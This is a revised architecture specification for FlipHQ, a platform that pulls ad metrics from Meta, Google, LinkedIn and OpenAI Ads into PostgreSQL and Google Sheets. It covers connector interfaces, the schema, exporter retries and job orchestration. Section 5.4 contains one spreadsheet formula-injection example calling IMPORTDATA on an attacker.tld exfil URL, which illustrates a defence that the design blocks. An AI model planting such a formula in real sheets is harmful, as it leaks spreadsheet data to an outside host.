# FlipHQ — Marketing Data Integration Platform
## System Design & Architecture Specification (Revision 2 — Post-Review)

> [!IMPORTANT]
> **Summary of Revision 2 Engineering Updates**:
> 1. **API Verification & Configurable Versions**: Added official documentation references for every endpoint, auth flow, permission, and reporting field across Meta Ads, Google Ads, LinkedIn Ads, OpenAI Ads, and Google Sheets; separated `DOCUMENTED_UNVERIFIED` capabilities from `LIVE_ACCOUNT_VERIFIED` capabilities; made all provider API versions runtime-configurable.
> 2. **Strict Connector Separation**: Replaced the monolithic connector base class with six single-responsibility contracts (`ConnectorAuthProvider`, `AccountDiscoveryService`, `FieldCatalogProvider`, `ReportExtractor`, `RecordNormalizer`, `ConnectorErrorClassifier`) where normalization is 100% independent of HTTP/API clients.
> 3. **Grain-Exact Unpartitioned Schema & Metric Semantics**: Removed premature PostgreSQL table partitioning; added metric aggregation rules (`SUM`, `RATIO_FROM_COMPONENTS`, `NON_ADDITIVE`) to prevent invalid summation of non-additive metrics (`reach`, `frequency`, `impression_share`); added explicit `account_currency`, `attribution_window`, and exact per-report-type uniqueness keys.
> 4. **Resilient Google Sheets Exporter**: Standardized on a managed `_fliphq_row_key` internal column, spreadsheet/worksheet-level concurrency locks, PostgreSQL `export_batch_checkpoints`, idempotent retry via key-column re-scan, `RAW` writes paired with separate `repeatCell` formatting, manual-edit conflict rules, and large-sheet cell budget controls.
> 5. **Decoupled Job Orchestration & Transactional Outbox**: Split `ingestion_runs` from `export_runs` (allowing failed exports to retry from PostgreSQL without re-querying ad APIs), introduced a PostgreSQL `outbox_events` relay to eliminate dual-write job loss, and moved cron scheduling out of Slice 1.
> 6. **Defense-in-Depth Tenant Security**: Added composite `(id, org_id)` foreign keys across all tenant entities, documented fail-closed PostgreSQL RLS session context handling (`SET LOCAL app.current_org_id`), defined destination authorization lifecycle, and mandated automated cross-tenant isolation tests.
> 7. **Micro-Sliced Implementation Scope**: Decomposed Slice 0 and Slice 1 into focused, verifiable engineering increments proving a single real Source -> PostgreSQL -> Google Sheets pipeline before building scheduling, full dashboards, or additional connectors.

---

## 1. Revised Component Architecture

### 1.1 Revised Component & Execution Boundary Diagram

```mermaid
flowchart TB
    subgraph Client["Minimal Vertical-Slice UI / API Client (React + TypeScript)"]
        UI["Auth, Connection Setup, Account Picker, Sync Trigger & Run Logs"]
    end

    subgraph ControlPlane["FastAPI Modular Monolith (backend/app)"]
        AuthMod["auth_orgs (JWT, Orgs, RBAC, RLS Context)"]
        ConnMod["source_connections (OAuth State, Token Vault, Refresh Locks)"]
        CatalogMod["catalog (Field Metadata, Aggregation Rules, Compatibility Engine)"]
        PipeMod["pipelines (Pipeline Definitions & Run Triggers)"]
        DestMod["destinations (Ownership Lifecycle & Sheet Tasks)"]
        ObsMod["observability (IngestionRuns, ExportRuns, AuditLogs)"]
    end

    subgraph ConnectorLayer["Separated Connector Architecture (modules/connectors)"]
        AuthP["ConnectorAuthProvider"]
        AccP["AccountDiscoveryService"]
        FieldP["FieldCatalogProvider"]
        ExtP["ReportExtractor (Vendor HTTP / GAQL Only)"]
        ErrP["ConnectorErrorClassifier"]
    end

    subgraph PureNormalization["Client-Independent Normalization (modules/normalization)"]
        Norm["RecordNormalizer (Pure Transforms, Currency Scaling, Grain Key Builder)"]
    end

    subgraph DurableDispatch["Transactional Outbox & Workers"]
        Outbox[("PostgreSQL outbox_events")]
        Relay["Outbox Relay (FOR UPDATE SKIP LOCKED)"]
        Redis[("Redis 7 (Celery Broker, Worksheet & Refresh Locks, Rate Buckets)")]
        IngestWorker["Ingestion Worker (Extract -> Normalize -> Warehouse Upsert)"]
        ExportWorker["Export Worker (Read Warehouse -> Sheets Exporter)"]
    end

    subgraph Storage["Central PostgreSQL 16 (Unpartitioned + RLS + Composite Org FKs)"]
        PG[("Entities, fact_ad_metrics, ingestion_runs, export_runs, export_batch_checkpoints")]
    end

    subgraph Exporters["Destination Exporters (modules/exporters)"]
        SheetsExp["GoogleSheetsExporter (_fliphq_row_key Index, RAW Writes, Format Batch)"]
    end

    UI <-->|"REST JSON"| ControlPlane
    ControlPlane <-->|"RLS-Scoped SQLAlchemy"| PG
    PipeMod -->|"Atomic Commit"| Outbox
    Relay -->|"Poll & Publish"| Outbox
    Relay -->|"Enqueue Task"| Redis
    Redis --> IngestWorker
    Redis --> ExportWorker

    ConnMod --> AuthP
    ConnMod --> AccP
    CatalogMod --> FieldP

    IngestWorker --> ExtP
    IngestWorker --> ErrP
    IngestWorker --> Norm
    IngestWorker <-->|"Idempotent Upsert + Outbox Emit"| PG

    ExportWorker <-->|"Read Normalized Metrics + Save Batch Checkpoints"| PG
    ExportWorker --> SheetsExp
    ExportWorker <-->|"Acquire Spreadsheet/Worksheet Lock"| Redis
```

---

## 2. API Verification Matrix & Official Documentation References

### 2.1 Verification Status Definitions
Every provider capability in code and documentation carries an explicit `VerificationStage`:
* **`DOCUMENTED_UNVERIFIED`**: Derived directly from official vendor documentation; **not yet executed against a live advertiser account in FlipHQ**. *(Current state of all 4 ad providers and Google Sheets prior to Slice 1 live credential testing).*
* **`CONTRACT_TESTED`**: Verified against recorded HTTP fixtures (`respx` / `pytest`) matching official schema payloads.
* **`LIVE_ACCOUNT_VERIFIED`**: Executed end-to-end against a real sandbox/production account with observed pagination, rate-limit headers, and edge cases recorded.

### 2.2 Configurable Provider API Versions
No connector hardcodes an API version in endpoint URLs or headers. All versions are controlled via `Settings` (environment variables) with safe defaults and per-connector override support:
* `META_GRAPH_API_VERSION="v27.0"` *(URL path prefix `https://graph.facebook.com/{version}/...`)*
* `GOOGLE_ADS_API_VERSION="v26"` *(URL path prefix `https://googleads.googleapis.com/{version}/...`)*
* `LINKEDIN_API_VERSION="202611"` *(HTTP header `Linkedin-Version: {version}` + `X-Restli-Protocol-Version: 2.0.0`)*
* `OPENAI_ADS_API_VERSION="v1"` *(Base URL `https://api.ads.openai.com/{version}/...`)*
* `GOOGLE_SHEETS_API_VERSION="v4"` *(Base URL `https://sheets.googleapis.com/{version}/...`)*

### 2.3 Provider-by-Provider Official Documentation & Capability Matrix

#### A. Meta Ads (`meta_ads`) — Status: `DOCUMENTED_UNVERIFIED`
* **Official Documentation References**:
  * Marketing API Overview & Versioning: https://developers.facebook.com/docs/marketing-api
  * OAuth 2.0 & Long-Lived Tokens: https://developers.facebook.com/docs/facebook-login/guides/access-tokens/get-long-lived
  * Permissions Reference (`ads_read`, `read_insights`, `business_management`): https://developers.facebook.com/docs/permissions
  * Ad Account Node & Discovery (`GET /{version}/me/adaccounts`): https://developers.facebook.com/docs/marketing-api/reference/ad-account
  * Ads Insights API (`GET/POST /{version}/act_{ad_account_id}/insights`): https://developers.facebook.com/docs/marketing-api/insights
  * Insights Parameters, Levels & Breakdowns: https://developers.facebook.com/docs/marketing-api/insights/parameters
  * Breakdown & Action Compatibility Rules: https://developers.facebook.com/docs/marketing-api/insights/breakdowns
  * Graph & Business Use Case Rate Limiting (`x-business-use-case-usage`, `x-ad-account-usage`): https://developers.facebook.com/docs/graph-api/overview/rate-limiting
* **Documented Capabilities & Constraints**:
  * **Auth**: OAuth 2.0 authorization code flow -> short-lived user token (~1–2h) exchanged via `oauth/access_token` (`grant_type=fb_exchange_token`) for a 60-day token, or Business System User token. Requires App Review for **Marketing API Access Tier** to access non-developer ad accounts.
  * **Account Discovery**: `GET /{version}/me/adaccounts?fields=id,account_id,name,currency,timezone_name,account_status,business`.
  * **Reporting Fields (Verified in Docs)**: `account_id`, `account_name`, `campaign_id`, `campaign_name`, `adset_id`, `adset_name`, `ad_id`, `ad_name`, `date_start`, `date_stop`, `impressions`, `clicks`, `inline_link_clicks`, `spend`, `reach`, `frequency`, `ctr`, `cpc`, `cpm`, `actions`, `action_values`.
  * **Pagination**: Cursor-based (`paging.cursors.after` / `paging.next`) with `limit`. Large date ranges or high-cardinality breakdowns can time out synchronously and require **Async Insights Jobs** (`POST /act_{id}/insights` -> poll `GET /{report_run_id}` until `async_percent_completion == 100` -> paginate `GET /{report_run_id}/insights`).
  * **Attribution**: Controlled via `action_attribution_windows` (e.g., `['7d_click', '1d_view']`) or unified campaign attribution setting (`use_unified_attribution_setting=true`).

#### B. Google Ads (`google_ads`) — Status: `DOCUMENTED_UNVERIFIED`
* **Official Documentation References**:
  * API Overview & Release Cadence: https://developers.google.com/google-ads/api/docs/start
  * OAuth 2.0 Scope (`https://www.googleapis.com/auth/adwords`): https://developers.google.com/google-ads/api/docs/oauth/overview
  * HTTP Headers (`Authorization`, `developer-token`, `login-customer-id`): https://developers.google.com/google-ads/api/docs/concepts/auth_http_headers
  * Developer Token Access Levels (Test / Basic / Standard): https://developers.google.com/google-ads/api/docs/first-call/developer-token
  * Accessible Customers (`GET /{version}/customers:listAccessibleCustomers`): https://developers.google.com/google-ads/api/docs/account-management/list-accessible-customers
  * Account Hierarchy (`customer_client` GAQL): https://developers.google.com/google-ads/api/docs/account-management/get-account-hierarchy
  * Streaming Reports (`POST /{version}/customers/{customer_id}/googleAds:searchStream`): https://developers.google.com/google-ads/api/docs/reporting/streams
  * Paginated Search (`POST /{version}/customers/{customer_id}/googleAds:search`): https://developers.google.com/google-ads/api/docs/reporting/paging
  * Field Metadata & Compatibility (`GoogleAdsFieldService`): https://developers.google.com/google-ads/api/docs/concepts/field-service
* **Documented Capabilities & Constraints**:
  * **Auth**: OAuth 2.0 (`access_type=offline`, `prompt=consent` for `refresh_token`) + platform `developer-token` header + `login-customer-id` (10-digit digits-only MCC ID when accessing client accounts through a manager account).
  * **Reporting Resources & Fields (Verified in Docs)**: Resources `customer`, `campaign`, `ad_group`, `ad_group_ad`; segments `segments.date`, `segments.device`, `segments.ad_network_type`; metrics `metrics.impressions`, `metrics.clicks`, `metrics.cost_micros` (integer micros: `1_000_000 = 1.00` account currency), `metrics.conversions`, `metrics.conversions_value`, `metrics.ctr`, `metrics.average_cpc`, `metrics.search_impression_share`.
  * **Pagination / Streaming**: `searchStream` returns a streamed array of `GoogleAdsRow` batches over a single HTTP connection without page tokens (recommended by Google for full report extraction); `search` uses `pageToken` / `nextPageToken` (fixed 10,000 row page size).
  * **Compatibility Constraint**: Selecting incompatible segments/metrics in GAQL raises `QueryError.PROHIBITED_SEGMENT_IN_SELECT_OR_WHERE_CLAUSE`; dynamic compatibility is queryable via `GoogleAdsFieldService` (`selectable_with`).

#### C. LinkedIn Ads (`linkedin_ads`) — Status: `DOCUMENTED_UNVERIFIED`
* **Official Documentation References**:
  * Advertising API Overview: https://learn.microsoft.com/en-us/linkedin/marketing/ads/overview
  * Monthly API Versioning (`Linkedin-Version: YYYYMM`): https://learn.microsoft.com/en-us/linkedin/marketing/versioning
  * 3-Legged OAuth 2.0 & Token Refresh (`r_ads`, `r_ads_reporting`): https://learn.microsoft.com/en-us/linkedin/shared/authentication/authorization-code-flow
  * Ad Accounts Discovery (`GET https://api.linkedin.com/rest/adAccounts?q=search`): https://learn.microsoft.com/en-us/linkedin/marketing/integrations/ads/account-structure/create-and-manage-account
  * Ad Analytics Reporting (`GET https://api.linkedin.com/rest/adAnalytics?q=statistics` and `q=analytics`): https://learn.microsoft.com/en-us/linkedin/marketing/integrations/ads-reporting/ads-reporting
* **Documented Capabilities & Constraints**:
  * **Headers Required on Every Call**: `Linkedin-Version: {LINKEDIN_API_VERSION}` (e.g., `202611`) and `X-Restli-Protocol-Version: 2.0.0`.
  * **Reporting**: `q=analytics` supports single pivot; `q=statistics` supports up to 3 pivots (`CAMPAIGN_GROUP`, `CAMPAIGN`, `CREATIVE`, `MEMBER_COUNTRY_V2`, etc.) with `timeGranularity=DAILY`.
  * **Fields Limit**: LinkedIn restricts `fields` projection on `adAnalytics` (max 20 metrics per request; requests requiring >20 metrics must explicitly Specify fields and avoid broad wildcard pulls). Verified fields: `impressions`, `clicks`, `landingPageClicks`, `costInLocalCurrency`, `costInUsd`, `externalWebsiteConversions`, `conversionValueInLocalCurrency`, `dateRange`, `pivotValues`.
  * **Pagination**: Offset-based via `start` and `count` query parameters.

#### D. OpenAI / ChatGPT Ads (`openai_ads`) — Status: `DOCUMENTED_UNVERIFIED`
* **Official Documentation References**:
  * OpenAI Developers Portal (Ads / Advertiser API section): https://developers.openai.com/ *(Base URL: `https://api.ads.openai.com/v1`)*
* **Documented Capabilities & Constraints (No Unverified Extrapolations)**:
  * **Auth**: Bearer token (`Authorization: Bearer <OPENAI_ADS_API_KEY>`) using an Advertiser API key generated in OpenAI Ads Manager -> Settings. Each key is scoped to a **single ad account** (no multi-account OAuth 2.0 discovery flow is assumed unless separately verified with OpenAI partner documentation).
  * **Hierarchy Management Endpoints**: `/v1/campaigns`, `/v1/ad_groups`, `/v1/ads` (documented cursor pagination via `limit`, `after`, `before`).
  * **Insights Reporting Endpoints**: `GET /v1/ad_account/insights`, `GET /v1/campaigns/{campaign_id}/insights`, `GET /v1/ad_groups/{ad_group_id}/insights`, `GET /v1/ads/{ad_id}/insights`.
  * **Pagination & Timezone Behavior**: Documented as returning **one UTC report payload with no pagination cursor** for the requested window (`time_granularity=daily`, `window_days` / `time_ranges`). FlipHQ **does not invent cursor pagination** for OpenAI Insights; instead, the ingestion orchestrator slices date ranges into supported small windows (`<= 7` or `<= 30` days) and validates actual response envelopes against a live advertiser key before production enablement.
  * **Documented Fields**: `campaign_id`, `campaign_name`, `readable_time`, `impressions`, `clicks`, `spend`, `ctr`. Any additional fields (such as conversion value or placement breakdowns) are marked `UNVERIFIED` until inspected against a live OpenAI Ads account.

#### E. Google Sheets API v4 (`google_sheets`) — Status: `DOCUMENTED_UNVERIFIED`
* **Official Documentation References**:
  * `spreadsheets.get`: https://developers.google.com/sheets/api/reference/rest/v4/spreadsheets/get
  * `spreadsheets.batchUpdate` (addSheet, repeatCell, dimension properties): https://developers.google.com/sheets/api/reference/rest/v4/spreadsheets/batchUpdate
  * `spreadsheets.values.batchGet`: https://developers.google.com/sheets/api/reference/rest/v4/spreadsheets.values/batchGet
  * `spreadsheets.values.batchUpdate`: https://developers.google.com/sheets/api/reference/rest/v4/spreadsheets.values/batchUpdate
  * `spreadsheets.values.append`: https://developers.google.com/sheets/api/reference/rest/v4/spreadsheets.values/append
  * Quotas & Limits (60 req/min/user, 300 req/min/project, 180s timeout, ~2 MB recommended payload, 10M cell workbook cap): https://developers.google.com/sheets/api/limits

---

## 3. Revised Separated Connector Architecture

### 3.1 Six Single-Responsibility Connector Interfaces

Vendor HTTP clients and canonical data normalization are **strictly decoupled**:
* Connectors live in `app/modules/connectors/<provider>/` and know how to talk to the vendor API and emit raw `RawProviderPage` payloads.
* Normalizers live in `app/modules/normalization/<provider>_normalizer.py` (implementing `RecordNormalizer`) and have **zero imports of `httpx`, OAuth, database sessions, or Celery**—they are pure functions over `(RawProviderRecord, NormalizationContext) -> NormalizedMetricRow`.

```python
from datetime import date, datetime
from decimal import Decimal
from enum import StrEnum
from typing import Any, AsyncIterator, Protocol
from pydantic import BaseModel, Field


class VerificationStage(StrEnum):
    DOCUMENTED_UNVERIFIED = "documented_unverified"
    CONTRACT_TESTED = "contract_tested"
    LIVE_ACCOUNT_VERIFIED = "live_account_verified"


class ReportType(StrEnum):
    ACCOUNT_DAILY = "account_daily"
    CAMPAIGN_DAILY = "campaign_daily"
    AD_GROUP_DAILY = "ad_group_daily"
    AD_DAILY = "ad_daily"


class AggregationBehavior(StrEnum):
    SUM = "sum"                                    # Safe to SUM across days & entities (impressions, clicks, spend)
    RATIO_FROM_COMPONENTS = "ratio_from_components" # Recompute SUM(num)/NULLIF(SUM(den),0) (ctr, cpc, cpm, roas)
    NON_ADDITIVE = "non_additive"                  # NEVER sum across days/breakdowns (reach, frequency, impression_share)


class ProviderCapabilities(BaseModel):
    provider: str
    configured_api_version: str
    verification_stage: VerificationStage
    auth_modes: list[str]                          # ["oauth2"] | ["api_key"]
    supports_refresh_token: bool
    supports_account_discovery: bool
    supported_report_types: list[ReportType]
    supported_breakdowns_by_report: dict[ReportType, list[str]]
    incompatible_field_pairs: list[tuple[str, str]] = Field(default_factory=list)
    max_days_per_request: int = 30
    pagination_mode: str                           # "cursor" | "stream" | "offset" | "single_window_unpaginated"


# 1. Authentication Contract
class ConnectorAuthProvider(Protocol):
    def build_oauth_authorize_url(self, state: str, redirect_uri: str) -> str: ...
    async def exchange_oauth_code(self, code: str, redirect_uri: str) -> "CredentialPayload": ...
    async def refresh_credentials(self, creds: "CredentialPayload") -> "CredentialPayload": ...
    async def validate_credentials(self, creds: "CredentialPayload") -> "ConnectionHealth": ...


# 2. Account Discovery Contract
class AccountDiscoveryService(Protocol):
    async def list_accessible_accounts(
        self, creds: "CredentialPayload"
    ) -> list["DiscoveredAdAccount"]: ...


# 3. Field Discovery & Compatibility Contract
class FieldCatalogProvider(Protocol):
    def get_capabilities(self) -> ProviderCapabilities: ...
    async def list_available_fields(
        self, creds: "CredentialPayload | None", external_account_id: str | None = None
    ) -> list["CatalogFieldSpec"]: ...
    def validate_query_compatibility(
        self, report_type: ReportType, metrics: list[str], dimensions: list[str]
    ) -> "CompatibilityResult": ...


# 4. Vendor-Specific Report Extraction Contract (API-client layer ONLY)
class ReportExtractor(Protocol):
    def extract_pages(
        self, creds: "CredentialPayload", query: "VendorExtractionQuery"
    ) -> AsyncIterator["RawExtractionPage"]: ...


# 5. Pure Client-Independent Normalization Contract (Zero HTTP / DB dependencies)
class RecordNormalizer(Protocol):
    def normalize_page(
        self, raw_page: "RawExtractionPage", ctx: "NormalizationContext"
    ) -> "NormalizationBatchResult": ...


# 6. Error Classification Contract
class ConnectorErrorClassifier(Protocol):
    def classify(self, exc: Exception) -> "ClassifiedConnectorError": ...
```

---

## 4. Revised Unified Data Model & Grain Specification (Unpartitioned)

### 4.1 No Premature Partitioning
`fact_ad_metrics` starts as a **standard unpartitioned PostgreSQL table** with targeted composite B-Tree indexes. Why:
* Standard PostgreSQL B-Tree indexes effortlessly handle 10M–30M rows (~5–15 GB) with millisecond index scans on `(org_id, ad_account_id, report_type, report_date)`.
* Avoiding partitioning initially allows clean foreign keys (`FOREIGN KEY (ad_account_id, org_id) REFERENCES ad_accounts(id, org_id)`), simpler Alembic migrations, and direct `UNIQUE` index enforcement without partition-key constraints.
* **Revisit Trigger**: Evaluate declarative monthly range partitioning only when `fact_ad_metrics` exceeds **50M rows** or `pg_stat_statements` P95 export read queries exceed `500ms`.

### 4.2 Exact Grain & Uniqueness Key for Every Report Type

Every row in `fact_ad_metrics` belongs to an explicit `report_type` and carries:
* `org_id UUID NOT NULL`
* `ad_account_id UUID NOT NULL`
* `provider TEXT NOT NULL` (`'meta_ads' | 'google_ads' | 'linkedin_ads' | 'openai_ads'`)
* `report_type TEXT NOT NULL`
* `report_date DATE NOT NULL`
* `external_campaign_id TEXT NOT NULL DEFAULT ''`
* `external_ad_group_id TEXT NOT NULL DEFAULT ''`
* `external_ad_id TEXT NOT NULL DEFAULT ''`
* `breakdown_key TEXT NOT NULL DEFAULT 'none'` *(canonical sorted `k=v` representation of requested breakdown dimensions, e.g. `country=US|device=MOBILE`, or `'none'` when unsegmented)*
* `attribution_window TEXT NOT NULL DEFAULT 'account_default'` *(e.g., `'7d_click_1d_view'`, `'30d_click'`, `'account_default'` — ensures two pipelines tracking different attribution windows never overwrite each other!)*
* `grain_hash CHAR(64) NOT NULL` — Deterministic `SHA-256` of:
  `v1|{org_id}|{provider}|{ad_account_id}|{report_type}|{report_date}|{external_campaign_id}|{external_ad_group_id}|{external_ad_id}|{breakdown_key}|{attribution_window}`

| `report_type` | Populated Entity IDs (Unused IDs = `''`) | Allowed Breakdowns | Exact Composite Uniqueness Grain |
| :--- | :--- | :--- | :--- |
| `account_daily` | `ad_account_id` (`campaign=''`, `ad_group=''`, `ad=''`) | Optional provider-supported segments (`device`, `country`, `publisher_platform`) | `(org_id, ad_account_id, 'account_daily', report_date, breakdown_key, attribution_window)` |
| `campaign_daily` | `ad_account_id`, `external_campaign_id` (`ad_group=''`, `ad=''`) | Optional provider-supported campaign breakdowns | `(org_id, ad_account_id, 'campaign_daily', report_date, external_campaign_id, breakdown_key, attribution_window)` |
| `ad_group_daily` | `ad_account_id`, `external_campaign_id`, `external_ad_group_id` (`ad=''`) | Optional provider-supported ad-group breakdowns | `(org_id, ad_account_id, 'ad_group_daily', report_date, external_campaign_id, external_ad_group_id, breakdown_key, attribution_window)` |
| `ad_daily` | `ad_account_id`, `external_campaign_id`, `external_ad_group_id`, `external_ad_id` | Optional provider-supported ad breakdowns | `(org_id, ad_account_id, 'ad_daily', report_date, external_campaign_id, external_ad_group_id, external_ad_id, breakdown_key, attribution_window)` |

**Database Unique Constraint**:
* `UNIQUE (org_id, ad_account_id, grain_hash)` backed by explicit `CHECK` constraints enforcing that `campaign_daily` requires `external_campaign_id <> '' AND external_ad_group_id = '' AND external_ad_id = ''` (and equivalently for `account_daily`, `ad_group_daily`, `ad_daily`).

### 4.3 Metric Metadata, Currency & Preventing Non-Additive Aggregation Bugs

`field_catalog` defines strict mathematical behavior for every metric:

| Metric (`canonical_name`) | Column / Storage | `aggregation_behavior` | Rollup / Export Rule |
| :--- | :--- | :--- | :--- |
| `impressions`, `clicks`, `link_clicks` | Typed `BIGINT NULL` | `SUM` | Safe `SUM(col)` across dates, campaigns, or breakdowns (within identical `report_type` & `breakdown_key` structure). |
| `spend`, `conversions`, `conversion_value` | Typed `NUMERIC(20,6) NULL` + `account_currency CHAR(3) NOT NULL` | `SUM` *(same currency only!)* | Safe `SUM(col)` **only when `COUNT(DISTINCT account_currency) == 1`**; multi-currency queries without an explicit `account_currency` group-by dimension are rejected by the query builder. |
| `ctr`, `cpc`, `cpm`, `roas`, `cpa` | Computed from additive components (never stored as authoritative rollup source) | `RATIO_FROM_COMPONENTS` | Computed at export/query time: e.g., `ctr = clicks / NULLIF(impressions, 0)`, `cpc = spend / NULLIF(clicks, 0)`, `cpm = (spend * 1000) / NULLIF(impressions, 0)`, `roas = conversion_value / NULLIF(spend, 0)`. |
| `reach`, `frequency`, `search_impression_share` | `reach BIGINT NULL` / `provider_metrics JSONB` | `NON_ADDITIVE` | **Blocked from `SUM()` aggregation** across dates or entities! Can only be exported at the exact `report_type`, `report_date`, and `breakdown_key` grain fetched from the provider API. Attempting to group/roll up weekly/monthly `reach` by summing daily rows raises `NonAdditiveMetricAggregationError`. |
| Provider-specific fields (e.g., `inline_post_engagement`, `cost_in_usd`, `video_p75_watched`) | `provider_metrics JSONB` + registered entry in `field_catalog` | Per-field `SUM` or `NON_ADDITIVE` | Preserves 100% of vendor-native metrics and `provider_dimensions JSONB` without schema-migration churn. |

---

## 5. Revised Google Sheets Exporter Design

### 5.1 Stable Internal Row Key (`_fliphq_row_key`)
Relying on user-mapped visible columns (`Campaign Name`, `Date`) fails whenever a user renames a campaign in Meta/Google Ads or chooses not to include `Campaign ID` in their report.
* Every FlipHQ-managed worksheet reserves **Column A** (header `_fliphq_row_key`, optionally hidden via `updateDimensionProperties.hiddenByUser=true` and protected with a warning-only protected range) OR an explicit `_fliphq_row_key` metadata column.
* Value format: `fk1:<grain_hash[:32]>` (deterministic 36-char ASCII key).
* Because row matching uses `_fliphq_row_key`, users can freely rename column headers, omit ID columns, or see updated `Campaign Name` values overwrite old names in place without creating duplicates.

### 5.2 Spreadsheet & Worksheet Concurrency Protection
1. **Validation prevents static collisions**: Two active `destination_tasks` cannot bind to the same `(spreadsheet_id, worksheet_name)` (`UNIQUE (spreadsheet_id, worksheet_name) WHERE is_active = TRUE`).
2. **Runtime Distributed Locks**:
   * **Worksheet Exclusive Lock**: `lock:gsheets:ws:{spreadsheet_id}:{normalized_worksheet_name}` (Redis token lock with watchdog renewal + DB `export_runs` active lease check) ensures two retries or manual triggers never interleave row index scans and batch writes on the same tab.
   * **Spreadsheet Structural Lock**: `lock:gsheets:doc:{spreadsheet_id}` (short-lived 15s lock) serializes `spreadsheets.batchUpdate` structural mutations (creating tabs, resizing grid dimensions, checking 10M workbook cell totals).

### 5.3 PostgreSQL Export State, Batch Checkpoints & Safe Retryability
* **`export_runs`**: Tracks `id`, `org_id`, `pipeline_id`, `ingestion_run_id`, `destination_task_id`, `status` (`QUEUED`, `SCANNING_SHEET`, `WRITING_BATCHES`, `FORMATTING`, `SUCCEEDED`, `FAILED`), `sheet_total_cells_before`, `rows_source_total`, `rows_unchanged_skipped`, `rows_updated`, `rows_appended`, `duplicate_keys_warned`, `error_code`, `error_detail`.
* **`export_batch_checkpoints`**:
  * Columns: `id`, `org_id`, `export_run_id`, `batch_seq INT`, `operation TEXT ('UPDATE' | 'APPEND' | 'FORMAT')`, `row_count INT`, `first_row_key TEXT`, `last_row_key TEXT`, `payload_checksum CHAR(64)`, `status TEXT ('PENDING' | 'IN_FLIGHT' | 'COMMITTED' | 'FAILED')`, `http_status INT NULL`, `completed_at TIMESTAMPTZ NULL`, `UNIQUE (export_run_id, batch_seq)`.
* **Crash-Safe Idempotent Retry Protocol**:
  * Suppose Worker 1 writes Batch 1 (`COMMITTED`), sends Batch 2 (`APPEND` 1,000 rows, `IN_FLIGHT`), Google Sheets commits those 1,000 rows, and Worker 1 loses network before marking Batch 2 `COMMITTED`.
  * When Worker 2 retries `export_run_id`, it **always re-reads Column A (`_fliphq_row_key`) via `values.batchGet`** before planning remaining batches.
  * The 1,000 rows appended during the crashed `IN_FLIGHT` Batch 2 are now discovered in Column A! The planner sees them as existing keys with matching values (`rows_unchanged_skipped += 1000`) and **does not re-append them**.

### 5.4 `RAW` Writes + Separate Cell Formatting
* **Step 1 (Data Write — Formula Injection Proof)**: All `values.batchUpdate` and `values.append` requests use `valueInputOption="RAW"`.
  * A campaign named `=IMPORTDATA("https://attacker.tld/exfil")` is stored strictly as a literal string, never evaluated as a formula!
  * Large integer IDs (`"120210948576120001"`) remain exact strings (never silently truncated to IEEE-754 float `120210948576120000`).
  * Numeric metrics (`Decimal` -> JSON `float`/`int`) and ISO dates (`YYYY-MM-DD` or serial date numbers when formatted) are written cleanly.
* **Step 2 (Presentation Formatting)**: Whenever headers are initialized or column mappings change (`destination_tasks.schema_fingerprint`), FlipHQ sends a single `spreadsheets.batchUpdate` with `repeatCell` `userEnteredFormat.numberFormat` per column (`CURRENCY`, `NUMBER`, `PERCENT`, `DATE`, `TEXT`).

### 5.5 Documented Manual Edit & Edge-Case Behavior

| User Action in Google Sheets | Deterministic FlipHQ Exporter Behavior |
| :--- | :--- |
| **User edits a metric/name cell inside mapped columns `B..K`** | On next sync covering that row's date, FlipHQ overwrites mapped columns `B..K` with authoritative warehouse values. |
| **User adds custom columns / formulas in `L..Z` (to the right of mapped columns)** | **100% Preserved**. FlipHQ only writes bounded column range `A{row}:{last_mapped_col}{row}`, leaving user formula columns untouched. |
| **User sorts or reorders rows in the worksheet** | **100% Supported**. Every export dynamically scans `A2:A` (`_fliphq_row_key`) to locate each key's current 1-based row number before building update ranges. |
| **User copy-pastes rows creating duplicate `_fliphq_row_key` values** | Exporter updates **only the first (topmost) row** matching `_fliphq_row_key`, leaves duplicate copies untouched rather than crashing, increments `export_runs.duplicate_keys_warned`, and logs exact duplicate row indices in `sync_logs` so the user can clean them up. |
| **User deletes a row (or clears `_fliphq_row_key`)** | Cleared-key rows are treated as unmanaged user rows (never overwritten); if the deleted key belongs to the active export dataset, FlipHQ appends a fresh canonical row at the bottom. |

### 5.6 Large Spreadsheet Handling
* **Key-Only Scan**: `values.batchGet` fetches only `_fliphq_row_key` (`Sheet!A2:A`), keeping index reads under ~1 MB even at 150,000 rows.
* **Contiguous Range Coalescing + Payload Cap**: Adjacent row updates merge into multi-row `ValueRange` blocks, capped at **2,000 rows or 1.5 MB JSON per HTTP request** (well below Google's 2 MB recommendation and 180s timeout).
* **Workbook Cell Guardrail**: Calls `spreadsheets.get(includeGridData=false)` to sum `rowCount * columnCount` across all tabs. Emits warning at `8,000,000` cells and aborts cleanly with `GSHEETS_WORKBOOK_CELL_CAP_NEAR` if projected `current_cells + new_rows * col_count > 9,500,000` (protecting against Google's hard 10,000,000 cell ceiling).

---

## 6. Revised Job Execution Lifecycle & Transactional Outbox

### 6.1 Decoupled Ingestion vs. Export State Machines

```mermaid
stateDiagram-v2
    state "IngestionRun (Source -> PostgreSQL)" as IR {
        [*] --> INGEST_QUEUED: Pipeline Triggered (Tx + Outbox)
        INGEST_QUEUED --> INGEST_RUNNING: Worker Acquires Pipeline Lock
        INGEST_RUNNING --> INGEST_SUCCEEDED: All Date Chunks Upserted + Emit Export Outbox
        INGEST_RUNNING --> INGEST_PARTIAL: Some Accounts Succeeded, Others Failed + Emit Export Outbox
        INGEST_RUNNING --> INGEST_FAILED: Fatal Auth / Query / Retries Exhausted
    }

    state "ExportRun (PostgreSQL -> Google Sheets)" as ER {
        [*] --> EXPORT_QUEUED: Triggered by Ingestion Outbox OR Manual Export Retry
        EXPORT_QUEUED --> EXPORT_SCANNING: Acquire Worksheet Lock & Scan _fliphq_row_key
        EXPORT_SCANNING --> EXPORT_WRITING: Diff & Persist Batch Checkpoints
        EXPORT_WRITING --> EXPORT_FORMATTING: All RAW Batches Committed
        EXPORT_FORMATTING --> EXPORT_SUCCEEDED: Release Lock
        EXPORT_SCANNING --> EXPORT_FAILED: Quota / Permission / Cell Limit
        EXPORT_WRITING --> EXPORT_FAILED: Batch Retry Exhausted (Checkpoints Saved)
        EXPORT_FAILED --> EXPORT_QUEUED: Retry Export ONLY (Zero Ad API Calls!)
    }
```

### 6.2 Transactional Outbox Pattern (`outbox_events`)
To guarantee a committed run is **never lost** if Redis is momentarily unreachable or the FastAPI/worker process crashes right after `session.commit()`:
